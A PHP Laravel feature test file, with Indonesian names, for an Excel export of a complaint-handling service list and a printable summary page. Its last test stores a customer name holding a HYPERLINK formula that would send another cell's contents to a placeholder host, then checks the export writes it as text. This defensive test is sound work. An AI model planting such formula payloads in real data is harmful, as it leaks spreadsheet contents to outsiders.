<?php

namespace Tests\Feature;

use App\Models\Konsumen;
use App\Models\Layanan;
use App\Models\Pengguna;
use App\Models\Perpanjangan;
use App\Support\Audit;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Support\Facades\Auth;
use OpenSpout\Reader\XLSX\Reader;
use Tests\TestCase;

class EksporRingkasanTest extends TestCase
{
    use RefreshDatabase;

    protected bool $seed = true;

    private function akun(string $username): Pengguna
    {
        return Pengguna::where('username', $username)->firstOrFail();
    }

    /** Layanan lisan hari ini untuk PIC tertentu; kategori 1 = Klaim, 2 = Polis. */
    private function layanan(string $pic, int $kategori, string $email, array $ubah = []): Layanan
    {
        Auth::setUser($this->akun('petugas1'));
        $p = $this->akun($pic);

        return Audit::run(function () use ($p, $kategori, $email, $ubah) {
            $l = Layanan::create([
                'konsumen_id' => Konsumen::create(['nama' => 'Nasabah Uji', 'email' => $email, 'telepon' => '081234567890'])->id,
                'kanal_id' => 1, 'kategori_id' => $kategori, 'jenis' => 'pengaduan', 'bentuk' => 'lisan', 'uraian' => 'Klaim kendaraan belum dibayar',
                'diterima_pada' => now()->subHour()->format('Y-m-d H:i:s'), 'divisi_tujuan_id' => $p->divisi_id, 'pic_id' => $p->id,
                'dicatat_oleh' => auth()->id(), ...$ubah,
            ]);
            Audit::etl($l->id);

            return $l->refresh();
        });
    }

    /** Baris lembar pertama file .xlsx dari respons unduhan. */
    private function baris($res): array
    {
        $reader = new Reader;
        $reader->open($res->baseResponse->getFile()->getPathname());
        $rows = [];
        foreach ($reader->getSheetIterator() as $sheet) {
            foreach ($sheet->getRowIterator() as $row) {
                $rows[] = $row->toArray();
            }
            break;
        }
        $reader->close();

        return $rows;
    }

    /** Alamat ekspor; rentang bawaan hari ini (layanan() mencatat satu jam lalu, jadi mulai dari kemarin). */
    private function ekspor(array $filter = []): string
    {
        return '/layanan/ekspor?'.http_build_query(['dari' => today()->subDay()->toDateString(), 'sampai' => today()->toDateString(), ...$filter]);
    }

    public function test_petugas_dan_pimpinan_bisa_ekspor_tanpa_email_dan_telepon(): void
    {
        $klaim = $this->layanan('pic.klm1', 1, 'rahasia1@contoh.id');
        $polis = $this->layanan('pic.pms1', 2, 'rahasia2@contoh.id');

        foreach (['petugas1', 'pimpinan'] as $u) {
            $res = $this->actingAs($this->akun($u))->get($this->ekspor())->assertOk();
            $this->assertStringContainsString('daftar_layanan_'.today()->subDay()->format('Ymd').'_'.today()->format('Ymd').'.xlsx', $res->headers->get('content-disposition'));
            $rows = $this->baris($res);

            $this->assertSame(['Nomor Layanan', 'Tanggal Diterima', 'Nama Konsumen', 'Kanal', 'Kategori', 'Jenis', 'Bentuk', 'Divisi Tujuan', 'PIC', 'Status', 'Tenggat', 'Tanggal Selesai', 'Metode Penyampaian Hasil'], $rows[0]);
            $this->assertEqualsCanonicalizing([$klaim->nomor, $polis->nomor], array_column(array_slice($rows, 1), 0));
            $isi = json_encode($rows);
            $this->assertStringNotContainsString('rahasia1@contoh.id', $isi);
            $this->assertStringNotContainsString('081234567890', $isi);
        }
    }

    public function test_ekspor_mengikuti_filter_dan_scope_pic(): void
    {
        $klaim = $this->layanan('pic.klm1', 1, 'a@contoh.id');
        $polis = $this->layanan('pic.pms1', 2, 'b@contoh.id');
        $langsung = $this->layanan('pic.klm1', 1, 'c@contoh.id', [
            'selesai_saat_diterima' => true, 'hasil' => 'Dijawab', 'metode_penyampaian' => 'telepon', 'pic_id' => null, 'divisi_tujuan_id' => null,
        ]);
        $nomor = fn ($res) => array_column(array_slice($this->baris($res), 1), 0);

        $this->actingAs($this->akun('petugas1'));
        $this->assertEqualsCanonicalizing([$klaim->nomor, $langsung->nomor], $nomor($this->get($this->ekspor(['kategori' => 1]))));
        $this->assertSame([$langsung->nomor], $nomor($this->get($this->ekspor(['status' => 'SELESAI']))));
        $this->assertSame([$polis->nomor], $nomor($this->get($this->ekspor(['q' => $polis->nomor]))));
        $this->assertSame('Telepon', $this->baris($this->get($this->ekspor(['status' => 'SELESAI'])))[1][12]);

        $this->assertSame([$klaim->nomor], $nomor($this->actingAs($this->akun('pic.klm1'))->get($this->ekspor())));
        $this->actingAs($this->akun('admin'))->get($this->ekspor())->assertForbidden();
    }

    public function test_dialog_ekspor_membawa_filter_aktif_dan_pilihan_cepat(): void
    {
        $this->travelTo('2026-12-31 10:00:00');
        $this->actingAs($this->akun('petugas1'))->get('/layanan?kategori=1&status=PROSES')
            ->assertSeeInOrder(['Ekspor Excel', 'id="dialog-ekspor"', 'role="dialog"', 'aria-modal="true"',
                'action="'.route('layanan.ekspor').'"', 'name="status" value="PROSES"', 'name="kategori" value="1"', 'Ekspor Daftar Layanan',
                'data-dari="2026-12-31" data-sampai="2026-12-31"', 'Hari Ini',
                'data-dari="2026-12-30" data-sampai="2026-12-30"', 'Kemarin',
                'data-dari="2026-11-30" data-sampai="2026-12-31"', '1 Bulan Terakhir',
                'data-dari="2026-09-30" data-sampai="2026-12-31"', '3 Bulan Terakhir',
                'data-dari="2026-06-30" data-sampai="2026-12-31"', '6 Bulan Terakhir',
                'data-dari="2025-12-31" data-sampai="2026-12-31"', '1 Tahun Terakhir',
                'name="dari" value="2026-11-30"', 'name="sampai" value="2026-12-31"', 'Unduh Excel'], false);

        $this->get('/layanan?dari=2026-10-01&sampai=2026-10-15')
            ->assertSeeInOrder(['id="dialog-ekspor"', 'name="dari" value="2026-10-01"', 'name="sampai" value="2026-10-15"'], false);
        $this->get('/layanan?dari=2026-10-01')
            ->assertSeeInOrder(['id="dialog-ekspor"', 'name="dari" value="2026-10-01"', 'name="sampai" value="2026-12-31"'], false);

        $this->actingAs($this->akun('admin'))->get('/layanan')->assertDontSee('Ekspor Excel')->assertDontSee('dialog-ekspor');
    }

    public function test_ekspor_menolak_rentang_tidak_lengkap_atau_terbalik(): void
    {
        $this->layanan('pic.klm1', 1, 'a@contoh.id');
        $this->actingAs($this->akun('petugas1'))->from('/layanan?kategori=1');
        $hari = fn (int $n) => today()->addDays($n)->toDateString();

        $this->get('/layanan/ekspor')->assertRedirect('/layanan?kategori=1')->assertSessionHasErrors(['dari', 'sampai']);
        $this->get($this->ekspor(['dari' => $hari(0), 'sampai' => $hari(-1)]))->assertSessionHasErrors(['dari' => 'Tanggal awal tidak boleh setelah tanggal akhir.']);
        $this->get($this->ekspor(['sampai' => $hari(1)]))->assertSessionHasErrors(['sampai' => 'Tanggal akhir tidak boleh setelah hari ini.']);
        $this->get($this->ekspor(['dari' => 'kemarin']))->assertSessionHasErrors('dari');
    }

    public function test_ekspor_hanya_memuat_rentang_dan_rentang_kosong_tidak_mengunduh(): void
    {
        $this->travelTo('2026-12-31 10:00:00');
        $this->layanan('pic.klm1', 1, 'a@contoh.id', ['diterima_pada' => '2026-11-09 23:59:00']);
        $awal = $this->layanan('pic.klm1', 1, 'b@contoh.id', ['diterima_pada' => '2026-11-10 00:00:00']);
        $akhir = $this->layanan('pic.klm1', 1, 'c@contoh.id', ['diterima_pada' => '2026-11-12 23:59:00']);
        $this->layanan('pic.klm1', 1, 'd@contoh.id', ['diterima_pada' => '2026-11-13 00:00:00']);
        $this->actingAs($this->akun('petugas1'));

        $baris = $this->baris($this->get('/layanan/ekspor?dari=2026-11-10&sampai=2026-11-12')->assertOk());
        $this->assertSame([$akhir->nomor, $awal->nomor], array_column(array_slice($baris, 1), 0));

        // Tanpa header Referer, back() akan mengarah ke unduhan di atas.
        $this->get('/layanan/ekspor?kategori=1&dari=2026-01-01&sampai=2026-01-31')
            ->assertRedirect('/layanan?kategori=1')->assertHeaderMissing('content-disposition')
            ->assertSessionHas('pesan', 'Tidak ada layanan pada rentang tanggal yang dipilih.');
    }

    public function test_ringkasan_berisi_semua_bagian(): void
    {
        $l = $this->layanan('pic.klm1', 1, 'nasabah@contoh.id');
        Auth::setUser($this->akun('pic.klm1'));
        Audit::run(function () use ($l) {
            Perpanjangan::create(['layanan_id' => $l->id, 'tambahan_hk' => 2, 'alasan' => 'Menunggu hasil survei', 'oleh' => auth()->id()]);
            Audit::etl($l->id);
        });

        foreach (['petugas1', 'pimpinan', 'pic.klm1'] as $u) {
            $this->actingAs($this->akun($u))->get("/layanan/{$l->id}/ringkasan")->assertOk()
                ->assertSeeInOrder(['Ringkasan Layanan', $l->nomor, 'Informasi Nasabah', 'nasabah@contoh.id', '081234567890',
                    'Pertanyaan atau Pengaduan', 'Klaim kendaraan belum dibayar', 'Penanganan', 'PIC Klaim Satu', 'Menunggu hasil survei',
                    'Riwayat Singkat', 'Layanan baru dicatat', 'Tenggat penyelesaian diperpanjang', 'Penyelesaian', 'Belum selesai'])
                ->assertSee('window.print()', false);
        }
        $this->actingAs($this->akun('petugas1'))->get("/layanan/{$l->id}")->assertSee(route('layanan.ringkasan', $l));
        $this->actingAs($this->akun('pic.klm2'))->get("/layanan/{$l->id}/ringkasan")->assertForbidden();
    }

    public function test_ringkasan_layanan_selesai_saat_diterima(): void
    {
        $l = $this->layanan('pic.klm1', 1, 'x@contoh.id', [
            'selesai_saat_diterima' => true, 'hasil' => 'Dijelaskan prosedur klaim', 'metode_penyampaian' => 'whatsapp', 'pic_id' => null, 'divisi_tujuan_id' => null,
        ]);

        $this->actingAs($this->akun('pimpinan'))->get("/layanan/{$l->id}/ringkasan")->assertOk()
            ->assertSee('Diselesaikan langsung saat diterima')
            ->assertSeeInOrder(['Penyelesaian', 'Dijelaskan prosedur klaim', 'WhatsApp'])
            ->assertDontSee('Belum selesai');
    }

    public function test_nama_berawalan_sama_dengan_ditulis_sebagai_teks_bukan_rumus(): void
    {
        $l = $this->layanan('pic.klm1', 1, 'f@contoh.id');
        $l->konsumen->update(['nama' => '=HYPERLINK("https://contoh.invalid/?"&C2,"Buka")']);

        $res = $this->actingAs($this->akun('petugas1'))->get($this->ekspor())->assertOk();
        $zip = new \ZipArchive;
        $zip->open($res->baseResponse->getFile()->getPathname());
        $sheet = $zip->getFromName('xl/worksheets/sheet1.xml');
        $zip->close();

        $this->assertStringNotContainsString('<f>', $sheet);
        $this->assertSame('=HYPERLINK("https://contoh.invalid/?"&C2,"Buka")', $this->baris($res)[1][2]);
    }
}
